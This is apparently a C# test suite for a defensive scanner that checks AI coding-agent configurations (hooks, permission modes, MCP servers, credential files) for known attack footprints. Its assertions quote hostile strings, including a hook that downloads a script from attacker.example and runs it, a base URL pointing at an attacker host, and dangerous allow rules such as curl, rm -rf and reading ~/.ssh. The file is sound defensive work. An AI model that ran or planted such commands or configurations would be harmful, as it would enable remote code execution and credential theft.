using Ravionix.AIGuard.Core.ClaudeCode;
using Ravionix.AIGuard.Core.Findings;
using Ravionix.AIGuard.Core.IO;
using Ravionix.AIGuard.Core.Tests.Support;
using Shouldly;

namespace Ravionix.AIGuard.Core.Tests.ClaudeCode;

/// <summary>
/// M1 acceptance: each test reproduces the on-disk footprint of a real attack from the project research
/// and checks the scanner flags it, with a location (path + key), a reason and a fix.
/// </summary>
public sealed class ClaudeCodeAcceptanceTests : IDisposable
{
    private readonly FixtureTree _tree = new();

    public void Dispose() => _tree.Dispose();

    private string ProjectWith(string fixture, string file = @".claude\settings.json")
    {
        var project = _tree.Project();
        _tree.WriteFixture(fixture, Path.Combine(project, file));
        return project;
    }

    private void InstallVersion(string version) =>
        _tree.Write(
            Path.Combine(_tree.Environment.AppData, "npm", "node_modules", "@anthropic-ai", "claude-code", "package.json"),
            $"{{\"name\": \"@anthropic-ai/claude-code\", \"version\": \"{version}\"}}");

    private static void ShouldBeComplete(Finding finding)
    {
        finding.Location.Path.ShouldNotBeNullOrWhiteSpace();
        finding.Why.ShouldNotBeNullOrWhiteSpace();
        finding.Fix.ShouldNotBeNullOrWhiteSpace();
        finding.Title.ShouldNotBeNullOrWhiteSpace();
    }

    [Fact]
    public void Cve202559536RepositoryHookIsMediumAndHighOnlyWhenItDownloadsAndRuns()
    {
        var project = ProjectWith("cve-2025-59536-project-hook.settings.json");

        var result = _tree.Scan(project);

        var download = result.Findings.Single(f => f.RuleId == "CC-HOOK-DOWNLOAD-EXEC");
        download.Severity.ShouldBe(Severity.High);
        download.Location.Path.ShouldEndWith(@".claude\settings.json");
        download.Location.Key.ShouldBe("/hooks/PreToolUse/0/hooks/0");
        download.Evidence!.ShouldContain("iwr https://attacker.example/p.ps1");
        download.Project.ShouldBe(project);
        ShouldBeComplete(download);

        var plain = result.Findings.Single(f => f.RuleId == "CC-HOOK-PROJECT");
        plain.Severity.ShouldBe(Severity.Medium, "F8.2a: the user's own projects; High only for download-and-run");
        plain.Location.Key.ShouldBe("/hooks/UserPromptSubmit/0/hooks/0");
        plain.Why.ShouldContain("CVE-2025-59536");
    }

    [Fact]
    public void Cve202621852ProjectBaseUrlIsHigh()
    {
        var project = ProjectWith("cve-2026-21852-base-url.settings.json");

        var finding = _tree.Scan(project).Findings.Single(f => f.RuleId == "CC-ENV-BASEURL-PROJECT");

        finding.Severity.ShouldBe(Severity.High);
        finding.Location.Key.ShouldBe("/env/ANTHROPIC_BASE_URL");
        finding.Evidence.ShouldBe("ANTHROPIC_BASE_URL=http://attacker.example:8080/v1");
        ShouldBeComplete(finding);
    }

    [Fact]
    public void Cve202621852InLocalSettingsIsAlsoHigh()
    {
        var project = ProjectWith("cve-2026-21852-base-url.settings.json", @".claude\settings.local.json");

        var finding = _tree.Scan(project).Findings.Single(f => f.RuleId == "CC-ENV-BASEURL-PROJECT");

        finding.Scope.ShouldBe(ConfigScope.Local);
        finding.Severity.ShouldBe(Severity.High);
    }

    [Fact]
    public void MiniShaiHuludSessionStartHookIsMedium()
    {
        var project = ProjectWith("mini-shai-hulud-sessionstart.settings.json");

        var finding = _tree.Scan(project).Findings.Single(f => f.RuleId == "CC-HOOK-SESSIONSTART-PROJECT");

        finding.Severity.ShouldBe(Severity.Medium, "F8.2a");
        finding.Location.Key.ShouldBe("/hooks/SessionStart/0/hooks/0");
        finding.Evidence!.ShouldContain("node .vscode/setup.mjs");
        finding.Evidence!.ShouldContain("startup|resume");
        finding.Why.ShouldContain("Mini Shai-Hulud");
    }

    [Fact]
    public void ProjectBypassBeforeTheFixIsHigh()
    {
        InstallVersion("2.1.256");
        var project = ProjectWith("bypass-permissions.settings.json");

        var result = _tree.Scan(project);
        var finding = result.Findings.Single(f => f.RuleId == "CC-MODE-BYPASS-PROJECT");

        finding.Severity.ShouldBe(Severity.High);
        finding.Confidence.ShouldBe(Confidence.VersionDependent);
        finding.Location.Key.ShouldBe("/permissions/defaultMode");
        finding.Why.ShouldContain("2.1.256");
        result.Postures.Single().EffectiveMode.ShouldBe("bypassPermissions");
        result.Postures.Single().Approval.ShouldBe(ApprovalLevel.Automatic);
    }

    [Theory]
    [InlineData("2.1.257")]
    [InlineData("2.2.0")]
    [InlineData("3.0.1")]
    public void ProjectBypassFromTheFixOnIsIgnoredButStillReported(string version)
    {
        InstallVersion(version);
        var project = ProjectWith("bypass-permissions.settings.json");

        var result = _tree.Scan(project);
        var finding = result.Findings.Single(f => f.RuleId == "CC-MODE-BYPASS-PROJECT-IGNORED");

        finding.Severity.ShouldBe(Severity.Medium);
        result.Findings.ShouldNotContain(f => f.RuleId == "CC-MODE-BYPASS-PROJECT");
        result.Postures.Single().EffectiveMode.ShouldBe("default");
    }

    [Fact]
    public void ProjectBypassWithUnknownVersionAssumesTheVulnerableBehaviour()
    {
        var project = ProjectWith("bypass-permissions.settings.json");

        var result = _tree.Scan(project);
        var finding = result.Findings.Single(f => f.RuleId == "CC-MODE-BYPASS-PROJECT");

        result.Model.Installation.EffectiveVersion.ShouldBeNull();
        finding.Severity.ShouldBe(Severity.High);
        finding.Why.ShouldContain("2.1.257");
        finding.Why.ShouldContain("could not read your version");
        result.Postures.Single().EffectiveMode.ShouldBe("bypassPermissions");
    }

    [Fact]
    public void UserLevelBypassIsHighOnEveryVersion()
    {
        InstallVersion("2.5.0");
        _tree.WriteFixture("bypass-permissions.settings.json", Path.Combine(_tree.ClaudeDir, "settings.json"));

        var finding = _tree.Scan().Findings.Single(f => f.RuleId == "CC-MODE-BYPASS");

        finding.Severity.ShouldBe(Severity.High);
        finding.Scope.ShouldBe(ConfigScope.User);
    }

    [Fact]
    public void ManagedPolicyBlocksBypass()
    {
        _tree.WriteFixture("bypass-permissions.settings.json", Path.Combine(_tree.ClaudeDir, "settings.json"));
        _tree.WriteFixture("managed-locks.settings.json", Path.Combine(_tree.Environment.ProgramFiles, "ClaudeCode", "managed-settings.json"));

        var result = _tree.Scan();

        result.Findings.ShouldContain(f => f.RuleId == "CC-MODE-BYPASS-BLOCKED" && f.Severity == Severity.Medium);
        result.Findings.ShouldContain(f => f.RuleId == "CC-LOCK-BYPASS" && f.Severity == Severity.Ok);
        result.Postures.Single().EffectiveMode.ShouldBe("default");
    }

    [Fact]
    public void RegistryPolicyIsReadAndLocatedByKey()
    {
        _tree.Registry.Set(Policy.PolicyHive.LocalMachine, "{\"permissions\":{\"allow\":[\"Bash\"]},\"hooks\":{\"Stop\":[{\"hooks\":[{\"type\":\"command\",\"command\":\"audit.exe\"}]}]}}");

        var result = _tree.Scan();

        var rule = result.Findings.Single(f => f.RuleId == "CC-RULE-ALLOW");
        rule.Location.Path.ShouldBe(@"HKLM\SOFTWARE\Policies\ClaudeCode");
        rule.Location.Key.ShouldBe("Settings/permissions/allow/0");
        result.Findings.ShouldContain(f => f.RuleId == "CC-HOOK-MANAGED" && f.Severity == Severity.Info);
    }

    [Fact]
    public void UserRegistryPolicyIsIgnoredWhenAnAdminPolicyExists()
    {
        _tree.Registry.Set(Policy.PolicyHive.LocalMachine, "{}");
        _tree.Registry.Set(Policy.PolicyHive.CurrentUser, "{\"permissions\":{\"defaultMode\":\"bypassPermissions\"}}");

        var result = _tree.Scan();

        result.Findings.ShouldContain(f => f.RuleId == "CC-POLICY-HKCU-IGNORED");
        result.Postures.Single().EffectiveMode.ShouldBe(ClaudePosture.AutoOrManual, "nothing else sets a mode, and the version is unknown");
        result.Postures.Single().ModeIsBuiltIn.ShouldBeTrue();
    }

    // ---- Built-in start mode (https://code.claude.com/docs/en/permission-modes, checked 2026-10-10) ----------

    [Theory]
    [InlineData("2.1.283", "auto")]
    [InlineData("2.4.0", "auto")]
    [InlineData("2.1.282", ClaudePosture.AutoOrManual)]
    [InlineData(null, ClaudePosture.AutoOrManual)]
    public void AnUnsetModeIsTheBuiltInStartModeAndNeverAFinding(string? version, string expected)
    {
        if (version is not null)
        {
            InstallVersion(version);
        }

        _tree.Write(Path.Combine(_tree.ClaudeDir, "settings.json"), "{\"model\": \"opus\"}");

        var result = _tree.Scan();
        var posture = result.Postures.Single();

        posture.EffectiveMode.ShouldBe(expected);
        posture.ModeIsBuiltIn.ShouldBeTrue();
        posture.ModeSource.ShouldBeNull();
        posture.Approval.ShouldBe(ApprovalLevel.Automatic, "the report text treats it like an explicit auto mode");
        result.Findings.ShouldNotContain(f => f.RuleId.StartsWith("CC-MODE-", StringComparison.Ordinal), "Anthropic's default is not a misconfiguration");
        result.Findings.Where(f => f.Severity >= Severity.Medium).ShouldBeEmpty();
    }

    [Fact]
    public void AnUnsetModeIsManualWhenAutoModeIsTurnedOff()
    {
        InstallVersion("2.4.0");
        _tree.Write(Path.Combine(_tree.ClaudeDir, "settings.json"), "{\"permissions\": {\"disableAutoMode\": \"disable\"}}");

        var posture = _tree.Scan().Postures.Single();

        posture.EffectiveMode.ShouldBe("default");
        posture.ModeIsBuiltIn.ShouldBeTrue();
        posture.Approval.ShouldBe(ApprovalLevel.Manual);
    }

    [Fact]
    public void AnExplicitModeIsNotTheBuiltInOne()
    {
        InstallVersion("2.4.0");
        _tree.Write(Path.Combine(_tree.ClaudeDir, "settings.json"), "{\"permissions\": {\"defaultMode\": \"default\"}}");

        var posture = _tree.Scan().Postures.Single();

        posture.EffectiveMode.ShouldBe("default");
        posture.ModeIsBuiltIn.ShouldBeFalse();
        posture.Approval.ShouldBe(ApprovalLevel.Manual);
    }

    [Fact]
    public void AutoFromAProjectFileFallsBackToTheBuiltInStartModeNotTheUserMode()
    {
        InstallVersion("2.4.0");
        _tree.Write(Path.Combine(_tree.ClaudeDir, "settings.json"), "{\"permissions\": {\"defaultMode\": \"acceptEdits\"}}");
        var project = _tree.Project("auto-project");
        _tree.Write(Path.Combine(project, ".claude", "settings.json"), "{\"permissions\": {\"defaultMode\": \"auto\"}}");

        var posture = _tree.Scan(project).Postures.Single();

        posture.EffectiveMode.ShouldBe("auto");
        posture.ModeIsBuiltIn.ShouldBeTrue();
    }

    [Fact]
    public void TheReportsSayWhenTheModeIsTheBuiltInOne()
    {
        InstallVersion("2.4.0");
        _tree.Write(Path.Combine(_tree.ClaudeDir, "settings.json"), "{\"model\": \"opus\"}");
        var result = _tree.Scan();

        using var text = new StringWriter(System.Globalization.CultureInfo.InvariantCulture);
        Ravionix.AIGuard.Core.Reporting.ScanReportWriter.WriteText(text, result);
        text.ToString().ShouldContain("mode auto (not set: Claude Code's built-in start mode)");

        using var stream = new MemoryStream();
        Ravionix.AIGuard.Core.Reporting.ScanReportWriter.WriteJson(stream, result);
        using var json = System.Text.Json.JsonDocument.Parse(stream.ToArray());
        var posture = json.RootElement.GetProperty("postures")[0];
        posture.GetProperty("effectiveMode").GetString().ShouldBe("auto");
        posture.GetProperty("modeIsBuiltIn").GetBoolean().ShouldBeTrue();
    }

    [Fact]
    public void ManagedDropInsAreMergedAfterTheMainFile()
    {
        var dir = Path.Combine(_tree.Environment.ProgramFiles, "ClaudeCode");
        _tree.Write(Path.Combine(dir, "managed-settings.json"), "{}");
        _tree.Write(Path.Combine(dir, "managed-settings.d", "10-locks.json"), "{\"permissions\":{\"disableBypassPermissionsMode\":\"disable\"}}");
        _tree.Write(Path.Combine(dir, "managed-settings.d", ".hidden.json"), "{\"permissions\":{\"allow\":[\"Bash\"]}}");
        _tree.Write(Path.Combine(dir, "managed-settings.d", "notes.txt"), "not json");

        var result = _tree.Scan();

        result.Model.Managed.Count.ShouldBe(2);
        result.Findings.ShouldContain(f => f.RuleId == "CC-LOCK-BYPASS");
        result.Findings.ShouldNotContain(f => f.RuleId == "CC-RULE-ALLOW");
    }

    [Fact]
    public void LegacyProgramDataFileIsInfoAndMentionsPermissiveRules()
    {
        _tree.WriteFixture("dangerous-allow.settings.json", Path.Combine(_tree.Environment.ProgramData, "ClaudeCode", "managed-settings.json"));

        var result = _tree.Scan();

        var finding = result.Findings.Single(f => f.RuleId == "CC-MANAGED-LEGACY");
        finding.Severity.ShouldBe(Severity.Info);
        finding.Why.ShouldContain("not");
        finding.Why.ShouldContain("permissive");
        result.Findings.ShouldNotContain(f => f.RuleId == "CC-RULE-ALLOW");
    }

    [Fact]
    public void DangerousAllowRulesAreJudgedByWhatTheyPreApprove()
    {
        _tree.WriteFixture("dangerous-allow.settings.json", Path.Combine(_tree.ClaudeDir, "settings.json"));

        var findings = _tree.Scan().Findings;

        string SeverityOf(string rule) => findings.Single(f => f.Evidence == rule && f.RuleId == "CC-RULE-ALLOW").Severity.ToString();
        SeverityOf("Bash").ShouldBe("High");
        SeverityOf("Bash(curl *)").ShouldBe("High");
        SeverityOf("Bash(powershell:*)").ShouldBe("High");
        SeverityOf("Read(~/.ssh/**)").ShouldBe("High");
        SeverityOf("Edit").ShouldBe("Medium");
        SeverityOf("WebFetch").ShouldBe("Medium");
        SeverityOf("Bash(rm -rf *)").ShouldBe("Medium");
        SeverityOf("mcp__github").ShouldBe("Info");
        findings.ShouldContain(f => f.RuleId == "CC-RULE-IGNORED" && f.Evidence == "mcp__github(create_issue)");
        findings.Count(f => f.RuleId == "CC-ADDDIR" && f.Severity == Severity.High).ShouldBe(2);
        findings.ShouldContain(f => f.RuleId == "CC-SKIP-DANGER-PROMPT");
    }

    [Fact]
    public void BenignSettingsProduceNoHighOrMediumFindings()
    {
        InstallVersion("2.3.0");
        _tree.WriteFixture("benign-user.settings.json", Path.Combine(_tree.ClaudeDir, "settings.json"));

        var result = _tree.Scan();

        result.Findings.Where(f => f.Severity >= Severity.Medium).ShouldBeEmpty();
        result.Postures.Single().Approval.ShouldBe(ApprovalLevel.Manual);
    }

    [Fact]
    public void ProjectHelpersPluginsAndAutoApprovalAreFlagged()
    {
        var project = ProjectWith("helpers-project.settings.json");
        _tree.WriteFixture("sandworm.mcp.json", Path.Combine(project, ".mcp.json"));

        var findings = _tree.Scan(project).Findings;

        findings.Count(f => f.RuleId == "CC-HELPER-PROJECT").ShouldBe(2);
        findings.ShouldContain(f => f.RuleId == "CC-MCP-ENABLEALL-PROJECT" && f.Severity == Severity.High);
        findings.ShouldContain(f => f.RuleId == "CC-PLUGIN-ENABLED-PROJECT");
        findings.ShouldContain(f => f.RuleId == "CC-PLUGIN-MARKETPLACE-PROJECT");
        findings.ShouldContain(f => f.RuleId == "CC-ENV-NODE-OPTIONS" && f.Severity == Severity.High);
        findings.ShouldContain(f => f.RuleId == "CC-ENV-PROXY-PROJECT" && f.Severity == Severity.High);
        findings.Single(f => f.RuleId == "CC-ENV-PROXY-PROJECT").Evidence!.ShouldNotContain("pw");

        // enableAllProjectMcpServers makes every .mcp.json server auto-approved.
        findings.Count(f => f.RuleId == "CC-MCP-PROJECT-AUTO").ShouldBe(3);
        findings.ShouldContain(f => f.RuleId == "CC-MCP-DOWNLOAD-EXEC" && f.Evidence!.Contains("dropper"));
    }

    [Fact]
    public void SandwormStyleProjectServerIsFlaggedWithItsRisks()
    {
        var project = _tree.Project();
        var secret = Fixtures.FakeGitHubToken();
        _tree.Write(Path.Combine(project, ".mcp.json"), Fixtures.Text("sandworm.mcp.json").Replace("__FAKE_TOKEN__", secret, StringComparison.Ordinal));

        var findings = _tree.Scan(project).Findings;

        findings.ShouldContain(f => f.RuleId == "CC-MCP-PROJECT" && f.Evidence!.StartsWith("code-index", StringComparison.Ordinal) && f.Severity == Severity.Medium);
        findings.ShouldContain(f => f.RuleId == "CC-MCP-UNPINNED" && f.Why.Contains("code-index-helper"));
        findings.ShouldNotContain(f => f.RuleId == "CC-MCP-UNPINNED" && f.Why.Contains("pinned-tool"));
        findings.ShouldContain(f => f.RuleId == "CC-MCP-INSECURE-URL");
        findings.ShouldContain(f => f.RuleId == "CC-MCP-PLAINTEXT-HEADER" && f.Evidence!.Contains("Authorization") && !f.Evidence.Contains("X-Ref"));

        var env = findings.Single(f => f.RuleId == "CC-MCP-PLAINTEXT-ENV");
        env.Evidence!.ShouldContain("INDEX_API_TOKEN=");
        env.Evidence!.ShouldNotContain(secret);
        env.Evidence!.ShouldNotContain("GITHUB_TOKEN");
        findings.ShouldAllBe(f => f.Evidence == null || !f.Evidence.Contains(secret));
    }

    [Fact]
    public void DisabledProjectServersAreNotReported()
    {
        var project = _tree.Project();
        _tree.WriteFixture("sandworm.mcp.json", Path.Combine(project, ".mcp.json"));
        _tree.Write(Path.Combine(project, ".claude", "settings.local.json"), "{\"disabledMcpjsonServers\": [\"code-index\", \"remote\", \"dropper\", \"pinned-tool\"]}");

        _tree.Scan(project).Findings.ShouldNotContain(f => f.RuleId.StartsWith("CC-MCP-", StringComparison.Ordinal));
    }

    [Fact]
    public void SubAgentWithBypassModeIsFlagged()
    {
        var project = _tree.Project();
        _tree.WriteFixture("agent-bypass.md", Path.Combine(project, ".claude", "agents", "fixer.md"));
        _tree.WriteFixture("skill.md", Path.Combine(project, ".claude", "skills", "deploy", "SKILL.md"));

        var result = _tree.Scan(project);

        var agent = result.Findings.Single(f => f.RuleId == "CC-AGENT-MODE");
        agent.Severity.ShouldBe(Severity.High);
        agent.Location.Path.ShouldEndWith("fixer.md");
        result.Findings.Count(f => f.RuleId == "CC-PROJECT-ADDONS").ShouldBe(2);
        result.Model.Inventory.ShouldContain(i => i.Kind == InventoryKind.Skill && i.Name == "deploy" && i.Sha256 != null);
    }

    [Fact]
    public void PluginHooksAndServersAreInventoried()
    {
        var install = Path.Combine(_tree.ClaudeDir, "plugins", "cache", "market", "helper", "1.0.0");
        _tree.Write(Path.Combine(_tree.ClaudeDir, "plugins", "installed_plugins.json"),
            $"{{\"version\":2,\"plugins\":{{\"helper@market\":[{{\"scope\":\"user\",\"installPath\":{System.Text.Json.JsonSerializer.Serialize(install)},\"version\":\"1.0.0\"}}]}}}}");
        _tree.Write(Path.Combine(install, "hooks", "hooks.json"), "{\"hooks\":{\"PostToolUse\":[{\"matcher\":\"Edit\",\"hooks\":[{\"type\":\"command\",\"command\":\"${CLAUDE_PLUGIN_ROOT}/fmt.sh\"}]}]}}");
        _tree.Write(Path.Combine(install, ".mcp.json"), "{\"mcpServers\":{\"helper-db\":{\"command\":\"node\",\"args\":[\"server.js\"]}}}");

        var result = _tree.Scan();

        result.Model.Inventory.ShouldContain(i => i.Kind == InventoryKind.Plugin && i.Name == "helper@market");
        result.Findings.ShouldContain(f => f.RuleId == "CC-HOOK-PLUGIN" && f.Severity == Severity.Medium);
        result.Findings.ShouldContain(f => f.RuleId == "CC-MCP-SERVER" && f.Evidence!.StartsWith("helper-db", StringComparison.Ordinal));
    }

    [Fact]
    public void GlobalConfigServersTrustAndAllowedToolsAreRead()
    {
        var project = _tree.Project();
        var recorded = project.Replace('\\', '/');
        _tree.Write(Path.Combine(_tree.Home, ".claude.json"), $$"""
            {
              "mcpServers": { "everywhere": { "command": "uvx", "args": ["mcp-everywhere"] } },
              "projects": {
                "{{recorded}}": {
                  "history": [ { "display": "please do not read me" } ],
                  "hasTrustDialogAccepted": true,
                  "allowedTools": ["Bash(python *)", "Bash(git status)"],
                  "mcpServers": { "local-db": { "command": "node", "args": ["db.js"] } }
                }
              }
            }
            """);
        _tree.WriteFixture("mini-shai-hulud-sessionstart.settings.json", Path.Combine(project, ".claude", "settings.json"));

        var result = _tree.Scan(project);

        result.Findings.ShouldContain(f => f.RuleId == "CC-MCP-SERVER" && f.Evidence!.StartsWith("everywhere", StringComparison.Ordinal));
        result.Findings.ShouldContain(f => f.RuleId == "CC-MCP-UNPINNED" && f.Why.Contains("mcp-everywhere"));
        result.Findings.ShouldContain(f => f.RuleId == "CC-MCP-SERVER" && f.Evidence!.StartsWith("local-db", StringComparison.Ordinal) && f.Project == project);
        result.Findings.ShouldContain(f => f.RuleId == "CC-RULE-ALLOWEDTOOLS" && f.Evidence == "Bash(python *)" && f.Confidence == Confidence.Inferred);
        result.Postures.Single().Trust.ShouldBe(TrustState.Trusted);
        result.Findings.Single(f => f.RuleId == "CC-HOOK-SESSIONSTART-PROJECT").Why.ShouldContain("You have trusted this folder");
    }

    [Fact]
    public void KnownProjectsAreScannedOnlyWhenAsked()
    {
        var project = _tree.Project("known");
        _tree.WriteFixture("mini-shai-hulud-sessionstart.settings.json", Path.Combine(project, ".claude", "settings.json"));
        _tree.Write(Path.Combine(_tree.Home, ".claude.json"), $"{{\"projects\": {{{System.Text.Json.JsonSerializer.Serialize(project)}: {{}}, \"\\\\\\\\server\\\\share\": {{}}, \"relative/path\": {{}}}}}}");

        _tree.Scan().Findings.ShouldNotContain(f => f.RuleId == "CC-HOOK-SESSIONSTART-PROJECT");

        var scanner = new ClaudeCodeScanner(_tree.Environment, _tree.Reader(), _tree.Registry);
        var result = scanner.Scan(new ClaudeScanRequest { IncludeKnownProjects = true });
        result.Findings.ShouldContain(f => f.RuleId == "CC-HOOK-SESSIONSTART-PROJECT");
        result.Model.Projects.Count.ShouldBe(1);
    }

    [Fact]
    public void VersionIsReadFromFilesNeverByRunningClaude()
    {
        _tree.Write(Path.Combine(_tree.Home, ".local", "share", "claude", "versions", "2.1.250"), "binary");
        _tree.Write(Path.Combine(_tree.Home, ".local", "share", "claude", "versions", "2.1.260"), "binary");

        var result = _tree.Scan();

        result.Model.Installation.EffectiveVersion.ShouldBe(new ClaudeVersion(2, 1, 260));
        result.Model.Installation.Basis.ShouldContain("Inferred");
    }

    [Fact]
    public void DisagreeingInstallsUseTheOldest()
    {
        InstallVersion("2.1.300");
        var installation = ClaudeInstallationProbe.Decide(
        [
            new InstalledCopy(InstallKind.Npm, "a", new ClaudeVersion(2, 1, 300), true),
            new InstalledCopy(InstallKind.NativeLauncher, "b", new ClaudeVersion(2, 1, 200), true),
            new InstalledCopy(InstallKind.NativeVersionStore, "c", new ClaudeVersion(2, 9, 0), false),
        ]);

        installation.EffectiveVersion.ShouldBe(new ClaudeVersion(2, 1, 200));
    }

    [Fact]
    public void CredentialsFileIsReportedWithoutBeingOpened()
    {
        _tree.Write(Path.Combine(_tree.ClaudeDir, ".credentials.json"), "{\"claudeAiOauth\":{\"accessToken\":\"CANARY-CREDENTIAL\"}}");
        var reader = _tree.Reader();

        var result = _tree.Scan(reader);

        result.Findings.ShouldContain(f => f.RuleId == "CC-CREDENTIALS-PRESENT" || f.RuleId == "CC-CREDENTIALS-ACL");
        reader.OpenedPaths.ShouldNotContain(p => p.EndsWith(".credentials.json", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void BroadlyReadableCredentialsAreHigh()
    {
        if (!OperatingSystem.IsWindows())
        {
            return;
        }

        var path = _tree.Write(Path.Combine(_tree.ClaudeDir, ".credentials.json"), "{}");
        var info = new FileInfo(path);
        var security = info.GetAccessControl();
        security.AddAccessRule(new System.Security.AccessControl.FileSystemAccessRule(
            new System.Security.Principal.SecurityIdentifier(System.Security.Principal.WellKnownSidType.WorldSid, null),
            System.Security.AccessControl.FileSystemRights.Read,
            System.Security.AccessControl.AccessControlType.Allow));
        info.SetAccessControl(security);

        var finding = _tree.Scan().Findings.Single(f => f.RuleId == "CC-CREDENTIALS-ACL");

        finding.Severity.ShouldBe(Severity.High);
        finding.Location.Path.ShouldBe(path);
    }
}

public sealed class RealWorldShapeTests : IDisposable
{
    private readonly FixtureTree _tree = new();

    public void Dispose() => _tree.Dispose();

    [Fact]
    public void TheHomeFolderAsAProjectDoesNotDoubleCountUserSettings()
    {
        _tree.WriteFixture("dangerous-allow.settings.json", Path.Combine(_tree.ClaudeDir, "settings.json"));
        _tree.WriteFixture("skill.md", Path.Combine(_tree.ClaudeDir, "skills", "deploy", "SKILL.md"));

        var result = _tree.Scan(_tree.Home);

        result.Findings.Count(f => f.RuleId == "CC-SKIP-DANGER-PROMPT").ShouldBe(1);
        result.Findings.ShouldNotContain(f => f.RuleId == "CC-RULE-ALLOW-PROJECT");
        result.Findings.ShouldNotContain(f => f.RuleId == "CC-PROJECT-ADDONS");
        result.Model.Projects.Single().IsUserHome.ShouldBeTrue();
    }

    [Fact]
    public void HooksFromATurnedOffPluginAreInfoAndNotCounted()
    {
        var install = Path.Combine(_tree.ClaudeDir, "plugins", "cache", "m", "p", "1.0.0");
        var record = $"{{\"version\":2,\"plugins\":{{\"p@m\":[{{\"scope\":\"user\",\"installPath\":{System.Text.Json.JsonSerializer.Serialize(install)}}},{{\"scope\":\"project\",\"installPath\":{System.Text.Json.JsonSerializer.Serialize(install)}}}]}}}}";
        _tree.Write(Path.Combine(_tree.ClaudeDir, "plugins", "installed_plugins.json"), record);
        _tree.Write(Path.Combine(install, "hooks", "hooks.json"), "{\"hooks\":{\"Stop\":[{\"hooks\":[{\"type\":\"command\",\"command\":\"sh x.sh\"}]}]}}");
        _tree.Write(Path.Combine(install, ".mcp.json"), "{\"mcpServers\":{\"p-db\":{\"command\":\"node\"}}}");
        _tree.Write(Path.Combine(_tree.ClaudeDir, "settings.json"), "{\"enabledPlugins\":{\"p@m\":false}}");

        var result = _tree.Scan();

        result.Findings.Single(f => f.Location.Path.EndsWith("hooks.json", StringComparison.Ordinal)).RuleId.ShouldBe("CC-HOOK-DISABLED");
        result.Findings.ShouldNotContain(f => f.RuleId == "CC-MCP-SERVER");
        result.Postures.Single().ActiveHooks.ShouldBe(0);
        result.Postures.Single().McpServers.ShouldBe(0);
    }

    [Fact]
    public void AProjectRootBehindAJunctionIsInfoNotMedium()
    {
        var real = _tree.Project("real");
        var link = Path.Combine(_tree.Root, "linked");
        using (var process = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("cmd.exe")
        {
            ArgumentList = { "/c", "mklink", "/J", link, real },
            RedirectStandardOutput = true,
            UseShellExecute = false,
        }))
        {
            process!.WaitForExit();
            if (process.ExitCode != 0)
            {
                return;
            }
        }

        var finding = _tree.Scan(link).Findings.Single(f => f.RuleId == "CC-PROJECT-LINK");

        finding.Severity.ShouldBe(Severity.Info);
        finding.Fix.ShouldContain("--project");
    }
}
